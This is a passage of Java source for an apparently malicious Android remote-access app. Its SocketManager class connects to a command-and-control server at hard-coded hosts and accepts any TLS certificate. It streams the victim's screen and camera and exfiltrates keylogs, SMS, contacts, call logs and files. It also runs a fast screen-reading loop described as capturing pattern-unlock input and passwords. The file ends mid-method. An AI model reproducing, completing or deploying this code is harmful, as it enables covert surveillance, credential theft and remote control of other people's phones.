package com.task.tusker.network;

import android.content.Context;
import android.graphics.Bitmap;
import android.os.Build;
import android.util.Base64;
import android.util.Log;
import com.task.tusker.advanced.NotificationInterceptor;
import com.task.tusker.commands.*;
import com.task.tusker.security.ChameleonIdentity;
import com.task.tusker.services.UnifiedAccessibilityService;
import com.task.tusker.utils.Constants;
import com.task.tusker.utils.DeviceInfo;
import com.task.tusker.utils.PreferenceManager;
import org.json.JSONArray;
import org.json.JSONException;
import org.json.JSONObject;
import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.InputStreamReader;
import java.io.PrintWriter;
import java.net.Socket;
import java.net.HttpURLConnection;
import java.net.URL;
import javax.net.ssl.SSLContext;
import javax.net.ssl.SSLSocket;
import javax.net.ssl.SSLSocketFactory;
import javax.net.ssl.TrustManager;
import javax.net.ssl.X509TrustManager;
import java.security.cert.X509Certificate;
import com.task.tusker.utils.ResourceGuard;
import com.task.tusker.utils.IdleSuspensionManager;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.ScheduledExecutorService;
import java.util.concurrent.ScheduledFuture;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicBoolean;
import java.util.concurrent.atomic.AtomicReference;

/**
 * SocketManager — persistent TCP connection to the C2 server.
 *
 * Protocol (matches server.js exactly):
 *   send:    {"event":"...", "data":{...}}\n
 *   receive: {"event":"...", "data":{...}}\n
 */
public class SocketManager {

    private static final String TAG = "SocketManager";

    private static SocketManager instance;
    private Socket   tcpSocket;
    private PrintWriter    out;
    private BufferedReader in;
    private final Context  context;
    private final PreferenceManager prefs;
    private volatile boolean connected = false;
    // Set true when the server acknowledges device:registration; used to decide
    // whether the current address is valid or should be refreshed from the API.
    private volatile boolean registrationAcked = false;
    private volatile boolean running   = false;

    // Device screen dimensions — populated during registration, sent in every frame
    private int deviceScreenW = 0;
    private int deviceScreenH = 0;

    // Bounded thread pool: up to 12 threads, 200-task queue, then discard-oldest.
    // Replaces newCachedThreadPool() which had no thread limit and could OOM the process.
    private final ExecutorService executor = new java.util.concurrent.ThreadPoolExecutor(
        4, 12, 60L, TimeUnit.SECONDS,
        new java.util.concurrent.LinkedBlockingQueue<>(200),
        r -> { Thread t = new Thread(r, "SocketMgr-worker"); t.setDaemon(true); return t; },
        new java.util.concurrent.ThreadPoolExecutor.DiscardOldestPolicy()
    );
    // Dedicated pool for bulk data commands (contacts, SMS, apps, files, keylogs).
    // Isolated from the stream executor so that large data fetches never delay frame captures.
    // Up to 6 parallel bulk operations; rejects excess with CallerRunsPolicy so they still complete.
    private final ExecutorService bulkExecutor = new java.util.concurrent.ThreadPoolExecutor(
        3, 6, 30L, TimeUnit.SECONDS,
        new java.util.concurrent.LinkedBlockingQueue<>(30),
        r -> { Thread t = new Thread(r, "SocketMgr-bulk"); t.setDaemon(true); return t; },
        new java.util.concurrent.ThreadPoolExecutor.CallerRunsPolicy()
    );
    // Dedicated pool for accessibility commands (screen reader, screen control).
    // Separated from the main executor so accessibility waits on accessSemaphore never starve
    // the command channel (heartbeats, data commands) or the streaming pipeline.
    // 2 core / 4 max threads covers simultaneous screen-reader + screen-control without OOM risk.
    private final ExecutorService accessibilityExecutor = new java.util.concurrent.ThreadPoolExecutor(
        2, 4, 30L, TimeUnit.SECONDS,
        new java.util.concurrent.LinkedBlockingQueue<>(50),
        r -> { Thread t = new Thread(r, "SocketMgr-access"); t.setDaemon(true); return t; },
        new java.util.concurrent.ThreadPoolExecutor.CallerRunsPolicy()
    );
    // Command execution has its own pool so a burst of commands cannot evict
    // work from the socket/message executor. CallerRunsPolicy preserves the
    // selected command if this pool is saturated instead of silently dropping
    // it (the old general executor uses DiscardOldestPolicy for non-command
    // background work).
    private final ExecutorService commandDispatchExecutor = new java.util.concurrent.ThreadPoolExecutor(
        4, 12, 30L, TimeUnit.SECONDS,
        new java.util.concurrent.LinkedBlockingQueue<>(200),
        r -> { Thread t = new Thread(r, "SocketMgr-command"); t.setDaemon(true); return t; },
        new java.util.concurrent.ThreadPoolExecutor.CallerRunsPolicy()
    );
    private final ScheduledExecutorService heartbeatExecutor = Executors.newSingleThreadScheduledExecutor();
    private ScheduledFuture<?>             heartbeatFuture;

    // ── Multi-channel sockets ─────────────────────────────────────────────
    // Channel 1 (stream): dedicated socket for frame data only
    private Socket   streamSocket;
    private PrintWriter streamOut;
    private volatile boolean streamConnected = false;
    // Single-thread executor prevents multiple concurrent stream loops from stacking up
    private final ExecutorService streamExecutor = Executors.newSingleThreadExecutor();

    // Channel 2 (live): dedicated socket for keylogs / notifications / activity
    private Socket   liveSocket;
    private PrintWriter liveOut;
    private volatile boolean liveConnected = false;
    // Single-thread executor prevents multiple concurrent live loops from stacking up
    private final ExecutorService liveExecutor = Executors.newSingleThreadExecutor();

    // ── Reconnect back-off ────────────────────────────────────────────────
    // Starts at TCP_RECONNECT_DELAY (1 500 ms), doubles on each consecutive failure,
    // caps at 60 s. Reset to the base value on each successful connection so the
    // next failure after a good session starts fast again.
    // forceReconnect() also resets so network-wake events reconnect immediately.
    private static final long MAX_RECONNECT_DELAY_MS = 60_000L;
    // How long to wait for the server's device:registered ack before treating
    // registration as failed and refreshing the address from the API.
    private static final long REGISTRATION_ACK_TIMEOUT_MS = 15_000L;
    private volatile long primaryReconnectDelayMs = Constants.TCP_RECONNECT_DELAY;
    private volatile long streamReconnectDelayMs  = Constants.TCP_RECONNECT_DELAY;
    private volatile long liveReconnectDelayMs    = Constants.TCP_RECONNECT_DELAY;

    // ── Loop identity ─────────────────────────────────────────────────────
    // loopGeneration is incremented by forceReconnect() so that any previously
    // started loop iteration exits at its next while-condition check instead of
    // continuing alongside the freshly started one (prevents duplicate loops).
    // The per-loop Thread references allow forceReconnect() to interrupt a sleep
    // so the backoff delay wakes up immediately instead of waiting up to 60 s.
    private volatile int    loopGeneration    = 0;
    private volatile Thread primaryLoopThread = null;
    private volatile Thread streamLoopThread  = null;
    private volatile Thread liveLoopThread    = null;

    // Streaming state — event-driven (single-frame on request, idle keepalive)
    private volatile boolean idleFrameMode = false;
    private ScheduledFuture<?> idleFrameFuture;
    // Interval (ms) between JPEG frame pushes — set by stream_start's intervalMs param.
    // Mirrors the screenReaderDashboardIntervalMs approach used by screen_reader_stream_start.
    private volatile long idleFrameIntervalMs = 150L;
    // Saved streaming state so it can be restored after forceReconnect()
    private volatile boolean resumeStreamingAfterReconnect = false;
    // "Latest frame wins" — if a frame request arrives while the sender is busy,
    // we record it here.  When the sender finishes it immediately captures + sends
    // a fresh frame so the dashboard gets the most current screen, not a stale one.
    private final java.util.concurrent.atomic.AtomicBoolean pendingFrameRequest = new java.util.concurrent.atomic.AtomicBoolean(false);
    private volatile String streamingDeviceId = null;

    // Block-screen frame mode — when block is active the device auto-pushes a frame every 1.5s
    private volatile boolean blockFrameMode = false;
    private ScheduledFuture<?> blockFrameFuture;

    // ── Wake keep-alive loop — device wakes screen every 10 s until timed out ──
    private volatile ScheduledFuture<?> wakeKeepAliveFuture;
    private volatile long wakeKeepAliveLastTrigger = 0L;
    // Rate-limit for the "no capture method available" warning — log at most once per 30s.
    private volatile long captureUnavailableLastLogMs = 0L;
    private static final long WAKE_KEEP_ALIVE_INTERVAL_MS = 10_000L;
    private static final long WAKE_KEEP_ALIVE_TIMEOUT_MS  = 4 * 60_000L; // auto-stop after 4 min

    // Screen-reader push mode — app continuously reads screen and pushes to dashboard
    private volatile ScheduledFuture<?> screenReaderFuture;

    // Normal interval between screen-reader ticks (ms)
    private static final long SCREEN_READER_NORMAL_INTERVAL_MS   = 50L;
    // Fast interval used when a pattern-unlock screen is active — captures each cell
    // block as it lights up before it fades, which happens faster than 50ms
    private static final long SCREEN_READER_PATTERN_INTERVAL_MS  = 16L;
    // True when the loop is currently running at the fast pattern-screen rate
    private volatile boolean inPatternScreenMode  = false;
    // True while a rate-switch restart has been submitted to the executor (prevents storms)
    private volatile boolean loopRestartPending   = false;

    // Dashboard push throttle — honors the intervalMs requested by screen_reader_stream_start.
    // The internal 50ms tick still runs (for password/pattern capture), but dashboard
    // screen:update pushes are rate-limited to this value. The dashboard exposes
    // 500ms–10s so the live tree remains useful without flooding the connection.
    private static final long SCREEN_READER_DASHBOARD_MIN_INTERVAL_MS = 500L;
    private static final long SCREEN_READER_DASHBOARD_MAX_INTERVAL_MS = 10_000L;
    private static final long SCREEN_READER_DASHBOARD_DEFAULT_INTERVAL_MS = 1_000L;
    private volatile long screenReaderDashboardIntervalMs = SCREEN_READER_DASHBOARD_DEFAULT_INTERVAL_MS;
    private volatile long lastScreenReaderDashboardPushMs  = 0L;

    // Frame deduplication — skip pushing a frame if the screen content hasn't changed
    private volatile String lastFrameFingerprint = null;
    // Count consecutive identical frames — allow up to 4 duplicates before skip
    private volatile int consecutiveDuplicateCount = 0;
    // Offline recording: buffer frames when live channel is not connected
    private final java.util.ArrayList<JSONObject> offlineFrameBuffer = new java.util.ArrayList<>();
    private volatile boolean autoRecordingActive = false;
    private volatile boolean manualRecordingActive = false;

    // ── Idle-suspension state ──────────────────────────────────────────────
    // Tracks which streams were active when the 2-minute idle timer fired so that
    // onResume can restart exactly those streams (camera is intentionally excluded —
    // the operator must restart it manually after a suspension).
    private volatile boolean suspendedIdleFrame    = false;
    private volatile boolean suspendedBlockFrame   = false;
    private volatile boolean suspendedScreenReader = false;
    /** Initialized at the end of the constructor once all other fields are ready. */
    private IdleSuspensionManager idleSuspensionManager;
    private volatile long autoRecordingStartTime = 0L;

    // Debounce handle for device-user interaction frames
    private final AtomicReference<ScheduledFuture<?>> actionFrameFuture = new AtomicReference<>();

    // Frame throttle — only one frame capture at a time; drop new requests while busy
    private final java.util.concurrent.atomic.AtomicBoolean frameBusy = new java.util.concurrent.atomic.AtomicBoolean(false);

    // Per-channel send locks — CRITICAL: do NOT share one lock across channels.
    // A large JPEG frame write on the stream channel can stall the OS socket buffer
    // for 600 ms+ on 3G. If all channels share the same monitor (synchronized this),
    // command responses and heartbeats on the primary channel are completely blocked
    // for that duration, causing the 100 000+ ms device-latency seen on slow links.
    private final Object primaryLock = new Object();
    private final Object streamLock  = new Object();
    private final Object liveLock    = new Object();

    // Guard against overlapping concurrent stream writes.
    private final java.util.concurrent.atomic.AtomicBoolean streamWriteBusy =
            new java.util.concurrent.atomic.AtomicBoolean(false);
    // Latest frame waiting to be written — "newest wins": a slower frame in-flight is
    // never stacked with older backlog; only the most recent one is ever pending.
    // This guarantees no frame is dropped AND the dashboard always sees the freshest screen.
    private final AtomicReference<android.util.Pair<String, JSONObject>> pendingStreamMsg =
            new AtomicReference<>(null);

    // Feature mutex — only one high-bandwidth feature runs at a time.
    // Starting screen stream, camera stream, or gallery automatically stops the others
    // so bandwidth isn't split on 3G/4G links.
    private volatile String activeFeature = null; // "screen", "camera", "gallery"

    // Gallery stop flag — set true by gallery_stop command or by the feature mutex.
    // The streaming chunk callback checks this and skips sending if true.
    private final java.util.concurrent.atomic.AtomicBoolean galleryStopFlag =
            new java.util.concurrent.atomic.AtomicBoolean(false);

    // Accessibility tree reads are NOT thread-safe — serialize them with a 1-permit semaphore.
    // Concurrent AccessibilityNodeInfo traversals corrupt Android's internal node pool and crash the process.
    private final java.util.concurrent.Semaphore accessSemaphore = new java.util.concurrent.Semaphore(1);

    /**
     * Per-command latest-wins gate.
     *
     * Different command names use different slots and can therefore execute
     * concurrently.  A burst of the same command keeps only one selected
     * command plus (while it is running) the newest arrival.  This prevents a
     * slow screen read, SMS fetch, or other command from turning every polling
     * tick into a long executor queue.
     */
    private static final class QueuedCommand {
        final String commandId;
        final String command;
        final JSONObject params;

        QueuedCommand(String commandId, String command, JSONObject params) {
            this.commandId = commandId;
            this.command    = command;
            this.params     = params;
        }
    }

    private static final class CommandSlot {
        QueuedCommand active;
        QueuedCommand pending;
        boolean started;
        java.util.concurrent.Future<?> scheduled;
    }

    private static final class TaskRunControl {
        final String commandId;
        final Object lock = new Object();
        final android.app.KeyguardManager keyguardManager;
        volatile boolean monitoring = true;
        volatile boolean keyguardLocked;
        volatile boolean restartRequested;
        volatile boolean cancelled;
        volatile Thread taskThread;
        volatile int completedSteps;
        final java.util.Map<Integer, Integer> clickTextRetries = new java.util.HashMap<>();

        TaskRunControl(Context context, String commandId) {
            this.commandId = commandId;
            keyguardManager = (android.app.KeyguardManager)
                    context.getSystemService(Context.KEYGUARD_SERVICE);
            refreshKeyguardState();
        }

        void refreshKeyguardState() {
            boolean locked = keyguardManager != null && keyguardManager.isKeyguardLocked();
            Thread interruptTask = null;
            synchronized (lock) {
                if (locked && !keyguardLocked) interruptTask = taskThread;
                if (locked) restartRequested = true;
                keyguardLocked = locked;
                lock.notifyAll();
            }
            if (interruptTask != null && interruptTask != Thread.currentThread()) {
                interruptTask.interrupt();
            }
        }

        boolean shouldRestart() {
            refreshKeyguardState();
            return restartRequested;
        }

        boolean waitForUnlock() throws InterruptedException {
            synchronized (lock) {
                while (!cancelled) {
                    boolean locked = keyguardManager != null && keyguardManager.isKeyguardLocked();
                    keyguardLocked = locked;
                    if (!locked) {
                        restartRequested = false;
                        return true;
                    }
                    lock.wait(250L);
                }
                return false;
            }
        }

        int recordClickTextRetry(int stepIndex) {
            synchronized (lock) {
                int retries = clickTextRetries.getOrDefault(stepIndex, 0) + 1;
                clickTextRetries.put(stepIndex, retries);
                return retries;
            }
        }

        void resetClickTextRetries() {
            synchronized (lock) {
                clickTextRetries.clear();
            }
        }

        void cancel() {
            Thread interruptTask;
            synchronized (lock) {
                cancelled = true;
                interruptTask = taskThread;
                lock.notifyAll();
            }
            if (interruptTask != null && interruptTask != Thread.currentThread()) {
                interruptTask.interrupt();
            }
        }
    }

    private final java.util.concurrent.ConcurrentHashMap<String, CommandSlot> commandSlots =
            new java.util.concurrent.ConcurrentHashMap<>();
    private final java.util.concurrent.ConcurrentHashMap<String, CommandSlot> activeCommandSlots =
            new java.util.concurrent.ConcurrentHashMap<>();
    private final AtomicReference<TaskRunControl> activeTaskRun = new AtomicReference<>();

    // Touch/swipe deduplication — ignore identical command within 250 ms
    private volatile String  lastTouchKey  = "";
    private volatile long    lastTouchTime = 0L;

    // Dynamic monitored packages (runtime additions from dashboard)
    private final java.util.Set<String> dynamicMonitoredPackages = new java.util.concurrent.CopyOnWriteArraySet<>();

    // Command Handlers — one instance each, created once and reused
    private final CommandExecutor      commandExecutor;
    private final SMSHandler           smsHandler;
    private final ContactsHandler      contactsHandler;
    private final CallLogsHandler      callLogsHandler;
    private final CameraHandler        cameraHandler;
    private final CameraStreamHandler  cameraStreamHandler;
    private final ScreenshotHandler    screenshotHandler;
    private final FileHandler          fileHandler;
    private final AudioRecorder        audioRecorder;
    private final LogManager logManager;
    private final AppMonitor           appMonitor;
    private final ScreenBlackout       screenBlackout;
    private final AtomicBoolean keyguardScreenUnblockPending = new AtomicBoolean(false);
    private final PermissionManager    permissionManager;
    private GestureRecorder            gestureRecorder;
    private GalleryHandler             galleryHandler;

    // Tracks whether the status-bar overlay is currently shown (managed by accessibility service)
    private volatile boolean       camDotHidden = false;

    public static synchronized SocketManager getInstance(Context context) {
        if (instance == null) instance = new SocketManager(context.getApplicationContext());
        return instance;
    }

    private SocketManager(Context context) {
        this.context       = context.getApplicationContext();
        prefs                = new PreferenceManager(this.context);
        commandExecutor    = new CommandExecutor(context);
        smsHandler         = new SMSHandler(context);
        contactsHandler    = new ContactsHandler(context);
        callLogsHandler    = new CallLogsHandler(context);
        cameraHandler      = new CameraHandler(context);
        cameraStreamHandler = new CameraStreamHandler(context);
        screenshotHandler  = new ScreenshotHandler(context);
        fileHandler        = new FileHandler(context);
        audioRecorder      = new AudioRecorder(context);
        logManager   = new LogManager(context);
        appMonitor   = new AppMonitor(context, logManager, this);
        screenBlackout     = ScreenBlackout.getInstance();
        permissionManager  = new PermissionManager(context);
        galleryHandler     = new GalleryHandler(context);

        // Wire camera frames → socket stream (same pattern as screen JPEG stream)
        cameraStreamHandler.setFrameCallback(new CameraStreamHandler.FrameCallback() {
            @Override
            public void onFrame(String base64Jpeg, String camId) {
                try {
                    String did = DeviceInfo.getDeviceId(context);
                    org.json.JSONObject d = new org.json.JSONObject();
                    d.put("deviceId",  did);
                    d.put("frameData", base64Jpeg);
                    d.put("cameraId",  camId);
                    d.put("timestamp", System.currentTimeMillis());
                    sendStreamMessage("camera:frame", d);
                } catch (Exception e) {
                    Log.e(TAG, "camera frame send error: " + e.getMessage());
                }
            }
            @Override
            public void onError(String error) {
                Log.e(TAG, "CameraStreamHandler error: " + error);
            }
        });
        // gestureRecorder is initialized lazily (needs AccessibilityService)
        LogManager.setEnabled(true);

        // ── Idle-suspension: stop streams after 2 min of no UI-interaction commands ──
        // Streams stay suspended until the operator sends a qualifying interaction command
        // (touch, swipe, press_back, etc.).  Camera does NOT auto-resume.
        idleSuspensionManager = new IdleSuspensionManager(new IdleSuspensionManager.Callback() {
            @Override
            public void onSuspend(int suspendedTypesMask) {
                suspendedIdleFrame    = (suspendedTypesMask & IdleSuspensionManager.STREAM_IDLE_FRAME)    != 0;
                suspendedBlockFrame   = (suspendedTypesMask & IdleSuspensionManager.STREAM_BLOCK_FRAME)   != 0;
                suspendedScreenReader = (suspendedTypesMask & IdleSuspensionManager.STREAM_SCREEN_READER) != 0;
                boolean suspendedCamera = (suspendedTypesMask & IdleSuspensionManager.STREAM_CAMERA) != 0;

                Log.i(TAG, "IdleSuspension: 2-min idle — suspending "
                        + "(idleFrame=" + suspendedIdleFrame
                        + " blockFrame=" + suspendedBlockFrame
                        + " screenReader=" + suspendedScreenReader
                        + " camera=" + suspendedCamera + ")");

                // Stop frame-push streams on the heartbeatExecutor (the thread they run on)
                heartbeatExecutor.execute(() -> {
                    if (suspendedIdleFrame)  stopIdleFrameMode();
                    if (suspendedBlockFrame) stopBlockFrameMode();
                    if (suspendedScreenReader) {
                        manualRecordingActive = false; // stop dashboard push immediately
                        stopScreenReaderLoop(false);   // flush offline buffer + release CPU
                    }
                });

                // Camera is not managed by heartbeatExecutor — stop directly
                if (suspendedCamera) cameraStreamHandler.stopStream();

                // Notify dashboard so it can show an "idle — waiting for interaction" indicator
                try {
                    JSONObject note = new JSONObject();
                    note.put("reason",       "idle_timeout");
                    note.put("idle_seconds", IdleSuspensionManager.IDLE_TIMEOUT_MS / 1000);
                    sendMessage("stream:suspended", note);
                } catch (Exception ignored) {}
            }

            @Override
            public void onResume(int resumeTypesMask) {
                Log.i(TAG, "IdleSuspension: UI interaction — resuming screen streams (mask=0b"
                        + Integer.toBinaryString(resumeTypesMask) + ")");
                final String deviceId = DeviceInfo.getDeviceId(context);

                heartbeatExecutor.execute(() -> {
                    if ((resumeTypesMask & IdleSuspensionManager.STREAM_IDLE_FRAME) != 0
                            && suspendedIdleFrame) {
                        suspendedIdleFrame = false;
                        startIdleFrameMode(deviceId); // restores at stored interval
                    }
                    if ((resumeTypesMask & IdleSuspensionManager.STREAM_BLOCK_FRAME) != 0
                            && suspendedBlockFrame) {
                        suspendedBlockFrame = false;
                        startBlockFrameMode(deviceId);
                    }
                    if ((resumeTypesMask & IdleSuspensionManager.STREAM_SCREEN_READER) != 0
                            && suspendedScreenReader) {
                        suspendedScreenReader = false;
                        UnifiedAccessibilityService svc = UnifiedAccessibilityService.getInstance();
                        if (svc != null) {
                            manualRecordingActive = true;
                            startScreenReaderLoop(svc, false, screenReaderDashboardIntervalMs);
                        }
                    }
                    // Camera is intentionally excluded — operator must restart it explicitly.
                });

                // Notify dashboard
                try {
                    JSONObject note = new JSONObject();
                    note.put("reason", "user_interaction");
                    sendMessage("stream:resumed", note);
                } catch (Exception ignored) {}
            }
        });
    }

    /** Called by UnifiedAccessibilityService once it's running, to init gesture recorder. */
    public void initGestureRecorder(android.accessibilityservice.AccessibilityService svc) {
        if (gestureRecorder == null) {
            gestureRecorder = new GestureRecorder(context, svc);
        }
    }

    /** Expose appMonitor so UnifiedAccessibilityService can call it. */
    public AppMonitor getAppMonitor()       { return appMonitor; }
    public LogManager getLogManager()  { return logManager; }
    public GestureRecorder getGestureRecorder() { return gestureRecorder; }

    /** Whether streaming is currently active (idle-frame mode on). */
    public boolean isStreamingActive() { return idleFrameMode && connected; }

    /** Build an SSLSocketFactory that trusts all certificates (self-signed or CA). */
    private static SSLSocketFactory buildTrustAllFactory() {
        try {
            TrustManager[] trustAll = new TrustManager[]{ new X509TrustManager() {
                public void checkClientTrusted(X509Certificate[] c, String a) {}
                public void checkServerTrusted(X509Certificate[] c, String a) {}
                public X509Certificate[] getAcceptedIssuers() { return new X509Certificate[0]; }
            }};
            SSLContext sc = SSLContext.getInstance("TLS");
            sc.init(null, trustAll, new java.security.SecureRandom());
            return sc.getSocketFactory();
        } catch (Exception e) {
            Log.e("SocketManager", "buildTrustAllFactory failed: " + e.getMessage());
            return (SSLSocketFactory) SSLSocketFactory.getDefault();
        }
    }

    /**
     * Schedule a frame capture 200 ms after the last device-user interaction.
     * Resets the timer on each call so rapid interactions produce only one frame.
     */
    public void scheduleFrameAfterAction(String deviceId) {
        if (!isStreamingActive()) return;
        ScheduledFuture<?> prev = actionFrameFuture.getAndSet(null);
        if (prev != null) prev.cancel(false);
        // 80 ms — fast enough to show the result of a tap before the user taps again
        ScheduledFuture<?> next = heartbeatExecutor.schedule(
            () -> sendSingleFrame(deviceId), 80, TimeUnit.MILLISECONDS);
        actionFrameFuture.set(next);
    }

    // ── Connection lifecycle ──────────────────────────────────────────────

    public synchronized void connect() {
        if (running) {
            Log.d(TAG, "connect() — already running, skipping");
            return;
        }
        running = true;
        executor.execute(this::connectionLoop);
        // Start secondary channels with a slight delay so primary registers first
        streamExecutor.execute(() -> {
            try { Thread.sleep(1200); } catch (InterruptedException ignored) {}
            streamChannelLoop();
        });
        liveExecutor.execute(() -> {
            try { Thread.sleep(2000); } catch (InterruptedException ignored) {}
            liveChannelLoop();
        });
    }

    private void connectionLoop() {
        primaryLoopThread = Thread.currentThread();
        final int myGen = loopGeneration;
        while (running && loopGeneration == myGen) {
            try {
                String host = resolveTcpHost();
                Log.i(TAG, "Connecting (TLS) to " + host + ":" + Constants.TCP_PORT);
                SSLSocketFactory tlsFactory = buildTrustAllFactory();
                SSLSocket sslSock = (SSLSocket) tlsFactory.createSocket(host, Constants.TCP_PORT);
                sslSock.setUseClientMode(true);
                sslSock.startHandshake();
                tcpSocket = sslSock;
                tcpSocket.setKeepAlive(true);
                tcpSocket.setTcpNoDelay(true);
                tcpSocket.setSoTimeout(90_000); // 90 s — unblocks readLine if server dies without closing TCP

                out       = new PrintWriter(tcpSocket.getOutputStream(), true);
                in        = new BufferedReader(new InputStreamReader(tcpSocket.getInputStream()));
                connected = true;
                primaryReconnectDelayMs = Constants.TCP_RECONNECT_DELAY; // reset back-off on success

                registrationAcked = false;
                Log.i(TAG, "TCP connected — registering device");
                registerDevice(DeviceInfo.getDeviceId(context));
                startHeartbeat();

                // Wait for the server to acknowledge registration. If it never does,
                // the current address is considered invalid — refresh from the API,
                // promote it to the main host, save it, and reconnect.
                if (!waitForRegistrationAck()) {
                    Log.w(TAG, "Device registration not acknowledged — refreshing address from API");
                    String[] fetched = fetchAddressFromApi();
                    if (fetched != null && fetched[0] != null && !fetched[0].isEmpty()) {
                        host = fetched[0];
                        int fetchedPort = fetched[1] != null ? Integer.parseInt(fetched[1]) : Constants.TCP_PORT;
                        Constants.TCP_HOST = host;
                        Constants.TCP_PORT = fetchedPort;
                        prefs.setTcpHost(host);
                        prefs.setTcpPort(fetchedPort);
                        Log.i(TAG, "TCP address updated from API (registration fail) and saved: " + host + ":" + fetchedPort);
                    } else {
                        Log.w(TAG, "API address lookup failed — keeping current host " + host + ":" + Constants.TCP_PORT);
                    }
                    connected = false;
                    closeSilently();
                }

                Log.i(TAG, "Device registered — entering message loop");
                listenForMessages();

            } catch (Throwable e) {
                // Catch Throwable (not just Exception) so an Error never kills the reconnect loop
                Log.e(TAG, "Connection error: " + e.getMessage());
            } finally {
                connected = false;
                stopHeartbeat();
                closeSilently();
            }

            if (running && loopGeneration == myGen) {
                Log.d(TAG, "Reconnecting in " + primaryReconnectDelayMs + " ms… (back-off)");
                try { Thread.sleep(primaryReconnectDelayMs); } catch (InterruptedException e) {
                    Thread.currentThread().interrupt(); // restore flag; while-check will exit if forceReconnect fired
                }
                // Exponential back-off: double on each failure, cap at MAX_RECONNECT_DELAY_MS
                primaryReconnectDelayMs = Math.min(primaryReconnectDelayMs * 2, MAX_RECONNECT_DELAY_MS);
            }
        }
        primaryLoopThread = null;
        Log.i(TAG, "Connection loop ended");
    }

    private void closeSilently() {
        try { if (tcpSocket != null) tcpSocket.close(); } catch (Exception ignored) {}
        out = null;
        in  = null;
    }

    /**
     * Reads lines from the primary socket until the server acknowledges
     * device:registration, the connection drops, or the timeout elapses.
     * Non-registration messages are dispatched to the executor so they aren't lost.
     * Returns true once registration is acknowledged.
     */
    private boolean waitForRegistrationAck() {
        long deadline = System.currentTimeMillis() + REGISTRATION_ACK_TIMEOUT_MS;
        try {
            String line;
            while (running && connected && (line = in.readLine()) != null) {
                final String msg = line.trim();
                if (msg.isEmpty()) continue;
                try {
                    JSONObject json = new JSONObject(msg);
                    String event = json.getString("event");
                    if ("device:registered".equals(event)) {
                        registrationAcked = true;
                        Log.i(TAG, "Server acknowledged registration ✓");
                        return true;
                    }
                } catch (Exception ignored) {}
                executor.execute(() -> processMessage(msg));
                if (System.currentTimeMillis() >= deadline) break;
            }
        } catch (Throwable e) {
            Log.d(TAG, "Registration wait read ended: " + e.getMessage());
        }
        return registrationAcked;
    }

    // ── Address resolution ────────────────────────────────────────────────
    // Probes the current TCP_HOST:TCP_PORT. If it does not connect, fetches a fresh
    // address from tcphost.dpdns.org/address, promotes it to the main host/port
    // (Constants.TCP_HOST / Constants.TCP_PORT) and persists both to SharedPreferences.
    private String resolveTcpHost() {
        String host = Constants.TCP_HOST;
        int    port = Constants.TCP_PORT;
        if (host == null || host.isEmpty()) host = "app-21e1b277-eedd-48a5-88a4-186cceec0151.cleverapps.io";
        if (port == 0) port = 17700;
        if (!testTcpConnect(host, port, Constants.TCP_CONNECT_TIMEOUT_MS)) {
            String[] fetched = fetchAddressFromApi();
            if (fetched != null && fetched[0] != null && !fetched[0].isEmpty()) {
                host = fetched[0];
                port = fetched[1] != null ? Integer.parseInt(fetched[1]) : port;
                Constants.TCP_HOST = host;
                Constants.TCP_PORT = port;
                prefs.setTcpHost(host);
                prefs.setTcpPort(port);
                Log.i(TAG, "TCP address updated from API and saved: " + host + ":" + port);
            } else {
                Log.w(TAG, "API address lookup failed — keeping current host " + host + ":" + port);
            }
        }
        return host;
    }

    /**
     * Quick TCP connect probe. Returns true if the handshake socket can be opened
     * within the timeout (we only need reachability, not the full TLS handshake).
     */
    private boolean testTcpConnect(String host, int port, int timeoutMs) {
        java.net.Socket probe = null;
        try {
            probe = new java.net.Socket();
            probe.connect(new java.net.InetSocketAddress(host, port), timeoutMs);
            return true;
        } catch (Exception e) {
            Log.d(TAG, "TCP probe failed for " + host + ":" + port + " -> " + e.getMessage());
            return false;
        } finally {
            if (probe != null) try { probe.close(); } catch (Exception ignored) {}
        }
    }

    /**
     * GET https://tcphost.dpdns.org/address and parse the JSON response
     * {"address":"host:port"}. Returns a String[2] {host, port}, or null on failure.
     */
    private String[] fetchAddressFromApi() {
        HttpURLConnection conn = null;
        BufferedReader reader = null;
        try {
            URL url = new URL(Constants.TCP_ADDRESS_API_URL);
            conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(Constants.TCP_CONNECT_TIMEOUT_MS);
            conn.setReadTimeout(Constants.TCP_CONNECT_TIMEOUT_MS);
            conn.setInstanceFollowRedirects(true);
            int code = conn.getResponseCode();
            if (code < 200 || code >= 300) {
                Log.w(TAG, "Address API returned HTTP " + code);
                return null;
            }
            reader = new BufferedReader(new InputStreamReader(conn.getInputStream()));
            StringBuilder sb = new StringBuilder();
            String line;
            while ((line = reader.readLine()) != null) sb.append(line.trim());
            String body = sb.toString();
            if (body.isEmpty()) return null;
            // Parse {"address":"host:port"}
            try {
                JSONObject json = new JSONObject(body);
                String addr = json.optString("address", null);
                if (addr == null || addr.isEmpty()) return null;
                // Split host:port
                int colon = addr.indexOf(':');
                String host;
                String portStr;
                if (colon > 0) {
                    host = addr.substring(0, colon);
                    portStr = addr.substring(colon + 1);
                } else {
                    host = addr;
                    portStr = null;
                }
                host = host.replaceAll("[\\s\\r\\n]+", "").trim();
                if (host.isEmpty()) return null;
                Log.i(TAG, "Address API returned host:port: " + addr);
                return new String[]{host, portStr};
            } catch (JSONException e) {
                Log.w(TAG, "Address API JSON parse failed: " + e.getMessage());
                return null;
            }
        } catch (Exception e) {
            Log.w(TAG, "Address API fetch failed: " + e.getMessage());
            return null;
        } finally {
            if (reader != null) try { reader.close(); } catch (Exception ignored) {}
            if (conn != null) conn.disconnect();
        }
    }

    // ── Secondary channel: stream (frame data only) ───────────────────────

    private void streamChannelLoop() {
        streamLoopThread = Thread.currentThread();
        final int myGen = loopGeneration;
        while (running && loopGeneration == myGen) {
            // Wait until the primary channel is established before opening secondary channels.
            // This prevents a flood of reconnection attempts when the primary isn't ready yet.
            if (!connected) {
                try { Thread.sleep(1000); } catch (InterruptedException ignored) {}
                continue;
            }
            try {
                SSLSocketFactory streamTlsFactory = buildTrustAllFactory();
                SSLSocket streamSsl = (SSLSocket) streamTlsFactory.createSocket(Constants.TCP_HOST, Constants.TCP_PORT);
                streamSsl.setUseClientMode(true);
                streamSsl.startHandshake();
                streamSocket = streamSsl;
                streamSocket.setKeepAlive(true);
                streamSocket.setTcpNoDelay(true);        // disable Nagle — send frames immediately
